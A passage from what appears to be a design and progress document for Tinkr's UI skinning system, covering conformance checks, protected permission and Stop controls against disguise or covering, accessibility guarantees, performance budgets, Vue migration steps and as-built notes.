| **Exhaust resources** | Size limits at compile time, node caps per instance, budgets (§5). | Budgets. A call over 50 ms switches that target to the default skin. |

**Claude and skins (D7).** `appearance.skins` is an ordinary setting. Claude's `change_setting` follows the chat's permission mode: asked in default mode, done without asking under "Always allow" or auto. That includes skins for the permission cards. The worst a mistaken change can do there is make a prompt ugly, because the action words and the visibility check don't depend on the skin.

**Why not sandbox render functions in a worker or iframe?** See §10.2. In short, the plugin that supplies the function already runs unsandboxed in the window, so a sandbox around its skin protects against nothing it couldn't do directly. It would cost an async hop per render and a serialized VM. Revisit this if plugins themselves are ever sandboxed.

---

## 3. Conformance

### 3.1 Every skinned control and view (structural; runs in `bun test` and in the app)

Checked after mount and after every update, scoped to the bundles whose VM objects changed:

1. **Every required bundle is placed exactly once.** For templates this is mostly decided at compile time by walking the AST: a required path must be bound, and a required list must be iterated. At runtime it is confirmed by counting `[data-tk-key]`.
2. **Right element.** `needs: 'button'` means a `<button>` (native Space and Enter). `focusable` means a button or an element with the bundle's `tabindex`. `region` means a non-zero box (checked only in the page).
3. **Bundle attributes are intact.** After the skin's update, every attribute the bundle sets matches. That catches code skins that write `aria-*` after `bind`.
4. **Accessible name.** Every interactive bundle element has one: `aria-label`, `aria-labelledby`, or non-empty text. The check doesn't read text: it confirms that a bundle with `attrs['aria-label']` keeps it, and that a bundle without one has a VM `label` the skin rendered. The renderer knows this from the binding, so it never reads `textContent`, which keeps `ui/inspect.ts`'s "no screen text in reports" rule.
5. **VM order equals DOM order** for list items (`compareDocumentPosition`). Visual order may differ through CSS (a ring), but reading and tab order follow the VM.
6. **Every required port is placed** and still holds its children.
7. **Budgets** (§5).

**On failure:** that instance is re-mounted with the default skin on the next microtask. A Console line goes under the skin's provider (for a JSON theme, `theme <id>`) naming the check, the target and the bundle key, for example `skin orrery.ring (tk-segmented) fell back: option "grid" is a <div>, needs a <button>`. `plugin_status` lists the skin's failures. `inspect_ui` reports `data-tk-skin="default"` and `data-tk-skin-fallback="needs-button"`, which are attributes only, with no text. After three failures of one skin on one target in a session, the target uses the default everywhere and Tinkr shows a toast: "The Orrery theme's tabs didn't work, so Tinkr's are shown. [Use Tinkr's look for this theme]".

### 3.2 Protected targets (structural plus geometric; in the page)

**The list.** One module, `src/ui/protected.ts`, which `ui/modify.ts`'s `offLimits` also imports (F6):

| Protected target | Today | Required bundles (content that must be shown) |
|---|---|---|
| Permission and plan card (`view:permission`) | `PermissionCard.vue:123`, part `chat.permission` | `verb`, `detail` (the command, path or plan; may fold behind a `more` bundle, which must then be present), every action (`allow`, `allowAlways`, `deny`…) with runtime text |
| Question card (`view:question`) | `QuestionCard.vue` | the question, every option, submit |
| Start-chat card | `StartChatCard.vue` | as the permission card |
| Stop button (`tk-stop`, or the composer's `stop` bundle) | `ComposerToolbar.vue:212` | `stop` |
| Edit-approval controls | CodeMirror merge view in `EditorPane.vue` | **Not skinnable** (third-party DOM). Layer-1 CSS geometry check only. |
| Command palette, Appearance panel, Tinkr's own confirm dialogs (`ConfirmDialog.vue`, Tinkr's own `Alerts`) | — | **Never skinned** (escape hatches, `data-tk-skins="off"`; D5). They still take the theme's tokens. |
| Safe-mode bar | `SafeModeBar.vue` | Needs no rule: it only shows while plugins and themes are off (F7) |
| A task's Stop in the Tasks panel | `TasksPanel.vue:149` | **Not protected** (D5): an ordinary icon button |

**Rules for protected templates** (checked at compile time): no static text, and every text node comes from the VM. No `<tk-base>`: a protected skin must draw the whole thing or not at all, so there's no partial default to hide behind. Every action bundle is a `<button>` whose children can only be `<tk-icon>`, because the runtime writes the text.

**Rules for protected code skins** (`skins:prompts`, D1), checked at runtime: every action is bound with `ctx.bind`, which writes the action word. The element's own text must equal that word (icons beside it are fine). The verb and detail must be rendered from the VM strings. While the card is pending, a `MutationObserver` on the skin's root re-runs the structural check after any change, and the geometric check on the next frame. If any check fails, the actions are disarmed until it passes or the default skin takes over. This catches a skin that changes the card *after* it was checked, which a one-off check would miss.

**Geometric check** (in the page). It runs when the protected element first renders, after layout (`requestAnimationFrame`), then on resize, on theme or style changes (`api.themes.onDidChange` already fires), and every 2 s while the card is pending (*proposed*):

| Check | Threshold (*proposed*) |
|---|---|
| Box of each action button | ≥ 24×24 CSS px (WCAG 2.2 target size, minimum) |
| Box of verb and detail | non-zero; detail not clipped (`scrollHeight ≤ clientHeight + 1` or it is in a scroll area, or `more` is present) |
| In view | inside the chat scroller's box or reachable by `scrollIntoView` (scrolled into view when it becomes pending, which `ChatView` already does) |
| Visible | `display`, `visibility`, `opacity` ≥ 0.9 and `filter`/`transform` scale ≥ 0.9 on it and every ancestor up to `chat` (`getComputedStyle` walk, at most about 15 elements) |
| Uncovered | `document.elementFromPoint` at the centre and at 4 inset points of each action returns it or a descendant |
| Readable | text colour against the nearest opaque background ≥ 4.5:1 for detail, ≥ 3:1 for buttons. If the background is an image or gradient (no opaque colour found), record "unknown", which doesn't fail. |
| Font | computed `font-size` ≥ 11 px for verb and detail |

**Arming.** A protected element's bundle handlers stay no-ops, and the elements carry `aria-disabled="true"` and `data-tk-state="checking"`, until the first geometric check passes. That is one frame. So there is never a moment when a disguised or covered card can be clicked. If the check fails:

1. Re-render that card with the default skin. If it was already the default, skip this step.
2. Check again. If it still fails, the cause is layer 1 (theme or plugin CSS, or an overlay). **Switch to the plain look while the card is pending**: drop the theme's stylesheet and every `api.styles` sheet (`stores/pluginStyles.ts` owns them all), keep tokens, check again, and restore everything when the card is answered. Then write a Console line naming the theme and plugins and show a toast saying why the window looked plain.
3. If it *still* fails (for example, a code plugin's overlay), show the request in a Tinkr-owned modal `<dialog>` in the browser's top layer, which no page `z-index` can cover, with Tinkr's default markup. Make sure page CSS can't hide that dialog: whether inline `!important` beats layered author `!important` in all three engines is **unverified**, so test it in the prototype. If it can't be guaranteed, mark the dialog with a random per-session attribute name so no stylesheet can target it.

**What this doesn't catch:** a purely visual cover with `pointer-events: none` drawn by a *code* plugin's overlay or by CSS pseudo-elements. Hit-testing skips such elements, so the button underneath still receives the click and the cover only changes what the user *sees*. Partial mitigation: `ui/overlays.ts` knows every `api.ui` overlay's box, so an overlay that intersects a pending card counts as covering (that API already has "holes"). Theme CSS pseudo-elements stay a residual risk. I recommend accepting it for 3.3.0 and documenting it.

### 3.3 The conformance test suite (for skin authors and Tinkr)

- `test/skinConformance.test.ts` runs every built-in default skin, every example skin, and the Orrery example against each target's **fixture VMs**: the contract's `example` plus edge fixtures (0, 1 and 12 options, icon-only, all disabled, long labels, each `labels` value, and for views every port and an empty-folder title bar).
- `api.skins.check(skinId)` runs the same structural suite in the app and returns the failures. The Appearance preview (§8) shows them. Claude's `plugin_status` lists them for a plugin's skins.
- e2e (`e2e/appearance.e2e.ts` gains a section) applies the Orrery theme in the second copy, checks geometric conformance on a real pending permission card (a free one: the `mkdir` card that `review.e2e.ts` already uses costs money, so use a **synthetic pending card** injected through the dev hook), and checks that a deliberately broken skin falls back.

---

## 4. Accessibility and keyboard guarantees

These hold under every skin, because the skin can't express their opposite:

| Guarantee | How |
|---|---|
| Roles, states and names | Only from bundles. Templates can't write them, and code skins that overwrite them fail check 3. |
| Keyboard model | In the headless part: radiogroup and tablist arrows with Home/End, roving `tabindex`, manual or automatic activation for tabs (`tabs.ts`'s `manual` prop), Escape for menus. The runtime's delegated `keydown` reaches it whatever element the skin used. |
| Focus survives re-rendering | After a patch, if the focused element was removed, the runtime re-focuses the element with the same `data-tk-key`. |
| Visible focus | Default skins use `:focus-visible` outlines in `--tk-focus`. For other skins this is checked lazily: on the first real keyboard focus of a bundle element (`matches(':focus-visible')`), compare its computed `outline-style` and `box-shadow` with the unfocused ones. If nothing differs, log a warning (not a failure: too many false positives with `::before` rings). |
| Reading and tab order | VM order (check 5). A ring or radial layout still reads and tabs in option order, and arrows mean previous and next, not compass directions. Templates get `$index` and `$count` for placement. |
| Motion | Skins are told to use `--tk-motion`, as components are (SPEC "Behaviour every component must have"). The Orrery example does. This can't be enforced; a reduced-motion audit is part of the preview. |
| Text size | `--tk-text-scale`. The preview renders at 1 and 1.5. |
| "Controls show" | It's in the VM (`showIcon`, `showLabel`), so a skin can't drop names when the user asked for them. The structural check confirms that with `labels === 'text'`, every bundle element of an item with a label contains that label's text node (the renderer knows; for code skins, a text node whose content equals the VM label must be inside the element). |
| Target size | 24×24 px for protected targets (failure), and for ordinary controls in the preview (a warning). |

---

## 5. Performance model and budgets

**Where the cost is.** Controls are small but numerous: hundreds of icon buttons, and tabs in every card. Views are few but large (the chat log). Skins run on mount and on VM change, and **never per frame** unless they schedule work through `ctx.frame`. Streaming replies change one message's VM many times a second.

**Design choices that keep it cheap.**
- Templates compile once to an instruction list. Static subtrees are hoisted into a `<template>` element and stamped with `cloneNode(true)`. Updates visit only dynamic bindings, and subtrees whose VM object kept its identity are skipped (structural sharing, §1.3).
- One delegated listener per event type per skin root (the SPEC's component rule), never per item.
- Keyed lists use a key-to-node map. Lists in controls are short. The chat log is not one template: its view skin gives a **row template per message kind**, and the runtime owns the list (keyed rows, patched only when that message's VM revision changes). So a skin can't make each token O(n).
- Conformance scoping: a structural re-check covers only changed bundles. Geometric checks are only for protected elements.

**Budgets** (*proposed*, p95, to be measured on the slowest supported engine, WebKitGTK on Linux, in the prototype before they become numbers in docs):

| Operation | Budget | Hard limit and what happens |
|---|---|---|
| Compile a template | ≤ 5 ms per 10k chars | > 50 ms: skin refused |
| Mount a control (≤ 40 nodes) | ≤ 0.15 ms | — |
| Patch a control | ≤ 0.05 ms | — |
| Mount 500 `IconButton`s (chat list scale) | ≤ 15 ms total | the gate for §6.2 |
| Mount the title bar view | ≤ 2 ms | — |
| Patch the title bar | ≤ 0.3 ms | — |
| Mount a chat message row | ≤ 0.5 ms | — |
| Patch a streaming row | ≤ 0.2 ms | p95 > 3× budget over 200 calls: default for that target, plus a notice |
| All skin work in one frame | ≤ 4 ms | — |
| Structural check per instance | ≤ 0.05 ms | — |
| Geometric check per protected element | ≤ 1 ms | — |
| One render-function call | — | > 50 ms once: default for that target, logged |

**Measuring.** The runtime times every `mount` and `update` per skin with the counters behind `api.perf` (`PerfApi`, `api.ts:2236-2243`), and the results show in `plugin_status` under the skin's provider. JSON themes appear as `theme <id>`. The existing `perf/` code and `docs/perf-ui-lag.md` are the place to fold this in. I haven't read them in depth.

---

## 6. How Vue views use skins

### 6.1 `<Tk>`: one generic adapter, generated types

```vue
<Tk name="segmented" v-model="appearance.controlLabels" :options="CONTROL_CHOICES" label="Controls show" />
<Tk name="section" title="Recent runs" collapsible>
  <template #body>…Vue content…</template>
</Tk>
```

- **`src/components/Tk.vue`** (generic on `N extends TkName`). In `setup`, `kit.create('tk-' + name, props, 'tinkr')` builds the binding synchronously, so `handle.slot(...)` elements exist before the template renders. Then a shallow `watch` on props calls `handle.update(patch)`. `v-model` is mapped by a new definition field, `vmodel: { prop: 'value', event: 'change' }`. Named Vue slots render with `<Teleport :to="handle.slot(name)">`, which works because `slot()` never returns null (`runtime.ts:137-147`). `onBeforeUnmount` disposes the binding.
- **Generated types:** `scripts/genTkTypes.ts` reads the built-in definitions' `props` and writes `src/kit/tk.generated.ts` (`interface TkProps { segmented: { options: SegmentedOption[]; value?: string; size?: 's' | 'm'; … } }`). Precise types come from an internal `tsType` hint on built-in `PropSpec`s. It isn't public, and plugins' components are typed loosely. A test fails when the file is stale, like `sdkVersion.generated.ts` (`CLAUDE.md` commands table).
- **Scoped CSS, a real migration cost (F8).** Vue's scoped styles put `data-v-xxx` on elements Vue renders, but the kit's DOM isn't Vue-rendered, so `.new-chat { … }` in an SFC stops reaching the button. `Tk.vue` forwards `class`, `style` and the parent's `data-v-*` attribute to the **skin's root element**. Under the default skin, existing root-level rules keep matching. Under another skin they still land on its root, which is what a parent's layout rules (margin, flex) should touch. Rules aimed at the inside of a control (`.new-chat svg`) must move into the default skin's CSS or use parts. Each migrated view needs that pass, and §6.5 counts it in the costs.
- **Refs.** Code that anchors a menu to a button (`TitleBar.vue:56-71` uses `projectButton.value.getBoundingClientRect()`) gets the element from the handler instead (`on.click(e, el)`), or from `defineExpose({ el })` on `IconButton`.

### 6.2 `IconButton.vue` and the name test

```vue
<IconButton icon="plus" label="New chat" command="chat.new" data-testid="new-chat" @click="emit('new-chat')" />
```

- Props: `icon` (a name or path data, through `kit/icons.ts`), **`label` (required by type)**, `command?` (the tooltip becomes `keys.hint(label, command)`), `pressed?`, `expanded?`, `haspopup?`, `size?`, `tone?`, `showLabel?: 'auto' | 'never'` ("Controls show" applies under `auto`).
- It renders through the kit as a `tk-icon-button` component (headless model plus default skin). That makes it skinnable by layer 2 like every other control, and it is one implementation for Vue, plugins and card buttons. `chat/blocks/dom.ts`'s `iconButton()` becomes a call to the same component, which removes the third copy (F10).
- **Performance gate:** if mounting 500 of them goes over 15 ms (§5) on WebKitGTK, the Vue component renders the default skin's markup itself, and a **golden-markup test** asserts that its output equals the kit default skin's for every fixture. Two renderers would then be kept honest by a test rather than by care. I expect the gate to pass, but it hasn't been measured.
- **`test/iconButtonNames.test.ts`** parses every `.vue` file with `@vue/compiler-sfc` (bundled with `vue`) and walks the template AST. It fails, with `file:line`, on:
  - an `<IconButton>` without `label` or `:label`;
  - any `<button>` whose children contain no text (only `AppIcon`, `svg` or `tk-icon`) and that lacks `aria-label`, `:aria-label` or `aria-labelledby`. **A `title` alone fails.** It is a weak name, and "Controls show" can't show it (F9). Today that is `git/GitPanel.vue:154, 167, 170, 173`.
  - TS-built buttons are covered by types (`iconButton(label, …)` requires `label`) and by the runtime structural check.

### 6.3 View models from Pinia stores and composables

- `src/views/<id>/contract.ts`: the VM type, the version, the ports, and the fixture `example`. No imports from Vue or stores, so it is safe to publish as `tinkr-views.md` the way `partsDoc` writes `tinkr-parts.md`.
- `src/views/<id>/model.ts`: `useTitleBarModel(): ShallowRef<TitleBarVM>`. It reads stores through `computed`, builds the snapshot with `share(prev, next)` (reusing equal sub-objects), and creates the handlers **once**. Handlers read the stores when called, so their identity never changes. Pure helpers sit beside it and are tested without a page, which is the existing rule in `CLAUDE.md` ("logic that can be tested without a page is kept out of the DOM files").
- `SkinnedView.vue` does `watch(vm, (v, p) => instance.update(v, p), { flush: 'pre' })`: one patch per tick, before Vue's own DOM work for the ports.
- Because each panel is its own Vue app (F11), the active skin for each target lives in `src/kit/skin/registry.ts` (a module singleton). It is watched through a Pinia store, `stores/skins.ts`, that exposes `revision`.

### 6.4 SFCs that mix logic and markup: the recipe

For each view, one pull request at a time, with the app working before and after:

1. **Extract the model.** Move refs, computeds, watchers and handlers from `<script setup>` into `src/views/<id>/model.ts`. Leave DOM measuring in handlers that receive `(event, el)`. Unit-test the model against fake stores.
2. **Write the contract and fixtures.**
3. **Turn the template into the default skin.** Copy the SFC's template into `src/views/<id>/default.html` using `tk-bind` and `{{ }}`, and move the scoped CSS to `default.css`, with classes prefixed `tkv-<id>-`. **Keep every `data-testid` and `data-tk-part` by putting them in bundles**, so the e2e scripts and themes keep working unchanged.
4. **Shrink the SFC** to `useModel()` plus `<SkinnedView>` plus Teleports for the ports.
5. **Gate it.** Run the conformance suite on the fixtures, the view's e2e (`layout`, `composer`, `appearance`), the help article if wording changed, and a screenshot comparison with the default skin in the second copy (it should be identical).

### 6.5 Inventory of Tinkr's views, ranked

Line counts are `total (script / template)` measured from the worktree. "Icon buttons" counts `tk-icon-button` mentions in the file. Visibility: **always** (on screen in the default layout), **chat** (while chatting), **often** (open in the default layout), **sometimes** (opened on demand).

| View | Lines | Icon buttons | Visibility | Coupling that sets the cost | Cost | Plan |
|---|---|---|---|---|---|---|
| `WindowControls.vue` | 60 (~30 / 18) | 0 | always (Win, Linux) | Window API, maximized state | S | With the title bar (3 required bundles; `null` on macOS) |
| `TitleBar.vue` | 184 (100 / 55) | 1 | always | Drag region (F15), git branch file watch, 2 menus, 10 child components (become 6 ports) | M | 3.1.0: prototype (step 2), then `view:titlebar@0` (step 4) |
| `PanelRail.vue` | 149 (83 / 42) | 6 | always | `--tk-nav` stacked/rail becomes variants; pin drop target (`data-pin-target`); `PanelList` popup | S–M | 3.1.0, `view:rail@0` (step 4) |
| `PanelTab.vue` | 34 | 0 | always | Text-only tab (`PanelTab.vue:20-25`); pointer dragging lives in DockLayout | S | 3.1.0 as a `tk-dock-tab` *control* (icon support), not a view (step 3) |
| `ComposerToolbar.vue` | 247 (155 / 74) | 1 | chat | **Stop is protected** (`:212`); pickers (`PickerMenu`) are ports | M | 3.1.0: Stop in the prototype; `view:composer@0` (step 5) |
| `ComposerInput.vue` | 142 (126 / 3) | 0 | chat | The text input itself | — | **Port**, never skinned |
| `ChatView.vue` | 711 (449 / 193) | 0 | chat | Message rows (`:475-564`), folding, scrolling, drag-drop, queue, permission and question cards inline | XL | 3.1.0 (step 5): split into `view:chatlog@0` (rows per kind) and the composer; cards become protected views placed through ports |
| `MessageBody.vue` | 318 (233 / 11) | 0 | chat | Markdown renderer and reply cards | — | Never a skin target; a port inside rows. Styled by layer 1, and cards by colour-only skins (`card:*`). |
| `PermissionCard.vue`, `StartChatCard.vue` | 247 (119 / 101), 180 | 7, 3 | chat, often | Protected; plan rendering (`MessageBody`), long-detail folding | L | 3.1.0 (step 5), `view:permission@1`, templates or `skins:prompts` code skins |
| `QuestionCard.vue` | 143 (60 / 57) | 2 | chat | Protected; multi-select answers | M | 3.1.0 (step 5), `view:question@1` |
| `ChatList.vue` | 841 (557 / 187) | 10 | often | Projects, search, rename in place, drag reordering, status texts | XL | 3.2.0+ (first panel). Uses `IconButton` from 3.1.0. |
| `TasksPanel.vue` | 291 (120 / 111) | 8 | sometimes | Transcript; a task's Stop is an ordinary button (D5) | M | 3.2.0+ |
| `git/GitPanel.vue` | 246 (100 / 96) | 8 | sometimes | 4 unnamed buttons (F9) | M | `IconButton` in 3.1.0; view later |
| `SearchPanel.vue`, `FileTree.vue`, `PluginsPanel.vue`, `BrowserPanel.vue`, `CapturePanel.vue` | 218–394 | 2–7 each | sometimes | File icons (`api.fileIcons`), native browser view (`browser.rs`) beside it | M each | Panel at a time, by demand, 3.2.0+ |
| `SettingsPanel.vue` | 665 (198 / 427) | 4 | sometimes | Large form, search across sections | L | Late; layer 2 reaches its controls in 3.1.0 |
| `DockLayout.vue` | 512 (423 / 88) | 1 | always | Pointer dragging, sashes, floats, geometry from `layout/geometry.ts`, cards never moved (F12) | XL | **Last**: a radial dock needs a pluggable layout geometry, not only a skin. Not promised for any release. |
| `CommandPalette.vue`, `AppearancePanel.vue`, `ConfirmDialog.vue`, `Alerts.vue` | — | — | — | Escape hatches (D5) | — | **Never skinned** (`data-tk-skins="off"`; controls inside use default skins; tokens still apply) |
| `SafeModeBar.vue` | — | — | only in safe mode | Shows only while plugins and themes are off | — | Needs no rule |
| `EditorPane.vue`, `TerminalView.vue`, `MarkupEditor.vue` | 472, 194, 794 | — | — | CodeMirror, xterm.js, canvas | — | **Never skinned**; their chrome (tabs, toolbars) can be |

Ranking by visibility ÷ cost gives the order of the steps in §7: title bar, rail, dock tabs, Stop, composer, chat log, cards, then panels on demand after 3.1.0.

---

## 7. Migration plan

### 7.1 3.1.0 ships all of it (decision D3)

3.1.0 is published only once step 6 is done. Each step is merged into `main` through its own pull request with the app working, and every step shares the number 3.1.0 (`CLAUDE.md` "Versions and releases"). Steps 1–2 can run side by side. Each later step needs the one before it.

| Step | What | Contracts |
|---|---|---|
| **1. Foundations** | `IconButton.vue` plus `test/iconButtonNames.test.ts`. Fix the 4 GitPanel buttons. Migrate the call sites in the shell (`TitleBar`, `PanelRail`), `ChatList`'s header and `ComposerToolbar`; the rest move panel by panel (the name test covers raw `<button>`s meanwhile). `Tk.vue` plus `scripts/genTkTypes.ts` plus `tk.generated.ts`, first used for Appearance's "Controls show" radiogroup (`AppearancePanel.vue:316`). The headless split of `tk-segmented` and `tk-tabs` with `src/kit/model/items.ts` (`kitSegmented.test.ts` and the tabs tests pass **unchanged**). The theme-CSS web address rule with `"remote"` (D2), and the trust warning in the approval dialog and docs. The design notes: a "Skins" section, and the Theming principle (F14) changed from "one markup" to "one behaviour, many markups". | none public yet |
| **2. Prototype gate** (branch `skins-prototype`, merged when its exit criteria pass) | `src/kit/skin/`: bundles with delegation, `template/parse.ts` and `compile.ts` (no DOM), `render.ts`, structural and geometric conformance, the pending watch, budgets, the activation registry. Targets `tk-segmented`, `view:titlebar`, `tk-stop` (with arming). `examples/themes/orrery/` (§9), reached through a dev hook (`window.__tinkrSkins.apply('orrery')`, like the existing `window.__tinkr…` hooks). | drafts, reviewed by the maintainer before step 3 |
| **3. Public layer 2** | `api.skins` (`register`, `use`, `list`, `targets`, `check`, `onDidChange`); `ThemeDefinition.skins` and `remote`; the `skins` and `skins:prompts` permissions. Control skins for `tk-segmented`, `tk-tabs`, `tk-switch`, `tk-chip`, `tk-icon-button`, `tk-section`, `tk-dock-tab`. Colour-only skins, replacing card skins (`registerSkin` alias, `skin:` line, `CardLooks.vue` listing the new skins). | controls `@1` |
| **4. Shell views** | `view:titlebar`, `view:rail` (§6.4 recipe for each). | `@0` (experimental) |
| **5. Chat** | `view:composer` (the input is a port). `view:chatlog` with a row template per message kind and runtime-owned keyed rows. Protected `view:permission` (with the start-chat card), `view:question` and `tk-stop`: geometric checks, arming, the pending watch, the plain-look fallback and the top-layer dialog. | composer and chat log `@0`; protected `@1` |
| **6. Appearance "Skins" and docs** | A choice per target, previews on fixtures (§9), the command "Appearance: use Tinkr's look". The `skins` help article, guide, skill, `docs/plugins.md`, generated `tinkr-views.md`, the release notes, the 3.1.0 tour. | — |

**Exit criteria for step 2:**
- Orrery passes conformance in WebKitGTK, WebView2 and (if available) WKWebView.
- A deliberately broken Orrery falls back each way: needs-button, a missing port, planets too small, a covered Stop, and a code skin that changes the Stop button after it was checked (caught by the pending watch).
- The budgets in §5 are measured and either met or revised. The streaming-row budget matters most for step 5.
- The `IconButton` gate (§6.2) is decided.
- `@scope` and the `!important`-in-top-layer questions are answered.
- The maintainer reviews the VM shapes for segmented, title bar and Stop.

**What this costs.** 3.1.0 becomes the largest release so far, and the icon work already built waits for all of it. The chat steps (5) are XL. **If step 5 runs long**, the natural cut line is to publish after step 4 and move step 5 into 3.2.0. The maintainer chose one release; I record the cut line only so the choice can be revisited with evidence (the streaming measurements in step 2).

#### Step 1 as built (2026-12-13)

Done, uncommitted, with `bun test` (2999 pass, 0 fail), `bun run typecheck` and `vite build` clean. Where it differs from the plan above:

- **`<Tk>` is `src/components/Tk.ts`**, a render function, not `Tk.vue`, so `test/tkAdapter.test.ts` mounts it without an SFC compiler (through `test/vueDom.ts`, whose renderer follows the current test page). Call sites still get checked props: vue-tsc rejects a wrong enum value, a missing required prop and a wrong `v-model` type.
- **Precise prop types live in the generator** (`src/kit/tkTypes.ts`, a side table of hints), not in a `tsType` field on `PropSpec`, so the public `PropSpec` is unchanged. `ComponentDefinition.vmodel` (`{ prop, event }`) is new and checked at registration; segmented, tabs, switch, number-stepper, combobox and tag-input have one.
- **`IconButton.vue` renders plain Vue markup for now** (`button.tk-icon-button` plus `AppIcon`). It moves onto the kit's `tk-icon-button` in step 3, once there is a skin runtime to gain from. `showLabel` is `'auto' | 'always'` (`always` sets `data-tk-label`); `'never'` had no use yet.
- **Bundle keys** are `root`, `option:<value>` and `tab:<id>`, written as `data-tk-key`. The binder writes only what changed since the last bind, because the runtime adds `component` parts to every root after `create`. Conformance check 3 (§3.1) has to allow for that.
- **D2 covers theme CSS and token values**, not `background` or `icon`: a single fixed picture can't carry what's on screen, and an existing test pinned `https` backgrounds as allowed. The first-use notice is a toast, not a blocking question.
- **Also fixed:** every mounted `AppIcon` added an icon-change listener and never removed it (uncommitted icon work); one shared counter (`components/iconRevision.ts`) replaces them.

#### Step 2 as built (2026-12-13)

Done, uncommitted, on `skins-prototype`: `bun test` 3099 pass, 0 fail; `bun run typecheck` and `vite build` clean; the dev hook is not in the production bundle.

**What exists.** `src/kit/skin/`:

| File | What |
|---|---|
| `template/parse.ts` | Scanner and allowlist, line:col errors, directive grammar, limits. Reuses the svg card's typed attribute checks (`svgPresentationValue`, without ids, references, names or roles). |
| `template/compile.ts` | Paths against the contract; null-guards (a nullable field is read only under a `tk-if` that checks it); every required bundle placed exactly once (`tk-if`/`tk-else` counted as min/max); `needs`; ports (known, once, never under `tk-if`/`tk-for`); protected rules. |
| `contract.ts` | `Contract` and VM `Shape`s (string, number, boolean, enum, bundle, icon, object, list; nullable where it matters); `bundlesOf`. |
| `render.ts` | The renderer: static parts cloned, keyed `tk-for` that moves only what moved and skips items that kept their identity, text only as text nodes. |
| `host.ts` | Picks the skin, mounts it in `div.tk-skin.tk-skin-<id>` (Tinkr's own code skin bare, so the default DOM is unchanged), times it, checks it, falls back in place, counts strikes. |
| `conformance.ts` | Structural checks 1–6 (one indexed pass), geometric checks, layout checks (`region`, `minSize`). |
| `protect.ts` | Arming and the pending watch. |
| `registry.ts` | Rules 1–7, three strikes, `onDidChange`; the kit remounts a target's instances on a change. |
| `css.ts` | Prefix scoping with `:where()`, `@layer tinkr, tinkr-components, tinkr-skins`, D2's URL rule, `:root`/`html`/`body` and `@import` refused. |
| `budget.ts`, `bench.ts` | Timings per skin and target, the 50 ms limit, the §5 bench. |
| `targets/` | `tk-segmented@1` (Tinkr's skin is the old code, moved), `view:titlebar@0.1` and `tk-stop@1` (Tinkr's skins are **templates**), with fixtures. |
| `orrery.ts`, `devHook.ts` | The example's variants; `window.__tinkrSkins`. |

`examples/themes/orrery/` has `orrery.json`, the ring and horizon, and `broken/` with one file per exit-criterion failure. Vue side: `components/SkinnedView.ts` (ports made before the slot renders), `components/skinned.ts` (`useSkinned`); `TitleBar.vue` and `ComposerToolbar.vue` switch to it **only while a non-default skin is chosen**, so the window is unchanged otherwise. Safe mode drives rule 1 (`main.ts`). Tests: `skinTemplate` (66), `skinConformance` (24), `skinRender` (6), `skinBudget` (3), `skinnedView` (1).

**Where it differs from the plan above.**
- **Tinkr's own title bar and Stop are templates**, not code: they dogfood the language, and they are what a failed skin falls back to. Their CSS is scoped like any skin's.
- **`TitleBarVM` gained** `actionsArea` and `window.area` (optional bundles carrying the `titlebar.actions` and `window.controls` parts, which sat on containers) and the window buttons' icons. `branch` and `window` are nullable objects.
- **The `window.*` buttons are a hard 24×24 rule** (`Contract.minSize`), §9.2's proposal: a failure after layout, not a preview warning.
- **Stop's word.** Stop is icon-only today, so its bundle has `aria-label="Stop"` and no `text`. The "the runtime writes the word" rule applies to actions that show one (the permission card's).
- **If Tinkr's own skin fails a geometric check** (the cause is layer 1 or an overlay), the action stays disarmed, the Console says so, and it is checked again every 2 s. The plain look and the top-layer dialog (§3.2 steps 2–3) are step 5.
- **Fallback is synchronous**, in the same scope element, not on the next microtask: no frame shows the broken skin.
- **Found on the way:** `test/dom.ts` didn't expose `MutationObserver`, so nothing observer-based ran under `bun test`. It does now.

**Exit criteria.**

| Criterion | Status |
|---|---|
| Orrery conforms | **In happy-dom: yes**, every fixture, mount and patch (`skinConformance`). **WebKitGTK, WebView2, WKWebView: not run.** The hook does it: `__tinkrSkins.apply('orrery')`, then `.check()` and `.status()`. |
| Broken Orrery falls back each way | **Yes, in happy-dom**, each failing the intended check: needs-button (compile error at `broken/ring-span.html 7:3`; and as code, `needs-button`), missing port (compile; and as code, `port`), small planets (`small`, after layout), covered Stop (`covered`, never armed, then Tinkr's Stop armed), late Stop (`attrs`, by the pending watch). Geometry is faked there; in an engine, `__tinkrSkins.stop('covered-stop')` and `apply('small-planets')`. |
| §5 budgets measured | **happy-dom only** (below): all within, after the structural check became one indexed pass (it was 0.096 ms p95 on the title bar). **The real numbers need an engine**: `__tinkrSkins.bench()`. The streaming-row budget has no target until step 5; "text-only patch of a view" is the nearest stand-in (0.009 ms). |
| `IconButton` gate (§6.2) | **Open**: `bench()` mounts 500 `IconButton.vue` with Vue against the 15 ms budget. It can't run under bun (no SFC compiler). |
| `@scope`, `!important` in the top layer | **Open**: `__tinkrSkins.engine()` reports `CSSScopeRule` and whether a modal `<dialog>`'s inline `!important` beats layered and unlayered `!important` rules. Scoping doesn't depend on `@scope` (selectors are prefixed). |
| Author reviews the VM shapes | **Open**: `SegmentedVM` (§1.3), `TitleBarVM` (`targets/titlebar.ts`), `StopVM` (`targets/stop.ts`). |

Budgets on happy-dom (bun 1.4.5, n = 200, after a warm-up; happy-dom has no style or layout engine, so these are JS and DOM costs only):

| Operation | Budget | p50 | p95 |
|---|---|---|---|
| compile ring.html / horizon.html (per 10k chars) | 5 | 0.54 / 0.52 | 0.75 / 0.58 |
| mount / patch tk-segmented, Tinkr's | 0.15 / 0.05 | 0.041 / 0.007 | 0.056 / 0.010 |
| mount / patch tk-segmented, Orrery's ring | 0.15 / 0.05 | 0.093 / 0.025 | 0.129 / 0.039 |
| mount / patch title bar, Tinkr's template | 2 / 0.3 | 0.167 / 0.012 | 0.325 / 0.029 |
| mount / patch title bar, Orrery's horizon | 2 / 0.3 | 0.169 / 0.051 | 0.311 / 0.092 |
| structural check (worst: title bar) | 0.05 | 0.015 | 0.029 |

#### Step 3 as built (2026-12-13)

Done, uncommitted. Two helpers built the control skins and the card skins side by side; I built the API, themes, settings and docs.

- **`api.skins`** (`kit/skin/api.ts`, wired in `plugins/host.ts`), as §8.1, with these choices:
  - A skin is exactly one of template, `mount` or colours; anything else is refused with a reason.
  - Template and colour-only skins need no permission. A theme can carry the same thing as data, so a permission would only stand in the way.
  - `use` refuses a skin that isn't offered yet, rather than remembering a name that may never come.
  - `check` draws every fixture off the page with a registry of its own, so nothing on screen changes and no strike is counted.
  - `targets()` gives each contract as JSON Schema.
- **Permissions.** `skins` and `skins:prompts` are in `Permission`, the approval dialog (`approval.ts`) and the plugin-tool card's list of powers (`claudeTools.ts`).
